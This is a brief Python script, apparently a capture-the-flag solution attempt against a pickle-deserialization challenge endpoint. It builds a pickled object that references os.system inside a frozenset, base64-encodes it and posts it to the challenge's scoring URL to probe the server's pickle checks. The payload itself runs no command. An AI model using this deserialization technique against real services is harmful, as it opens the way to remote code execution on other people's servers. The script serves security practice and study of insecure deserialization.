import requests
import base64
import pickle
import os


def query(input_data):
    response = requests.post("http://pickle.advml.com/score", json={"data": input_data})
    return response.json()

class MyOsSystemWrapper:
    def __init__(self):
        self.os_system = os.system

# Create a frozenset with an instance of MyOsSystemWrapper
my_frozenset = frozenset({MyOsSystemWrapper()})


obj = pickle.dumps({"thing": [1, 2, my_frozenset]})
data = base64.b64encode(obj).decode()

print("result: ", query(data))
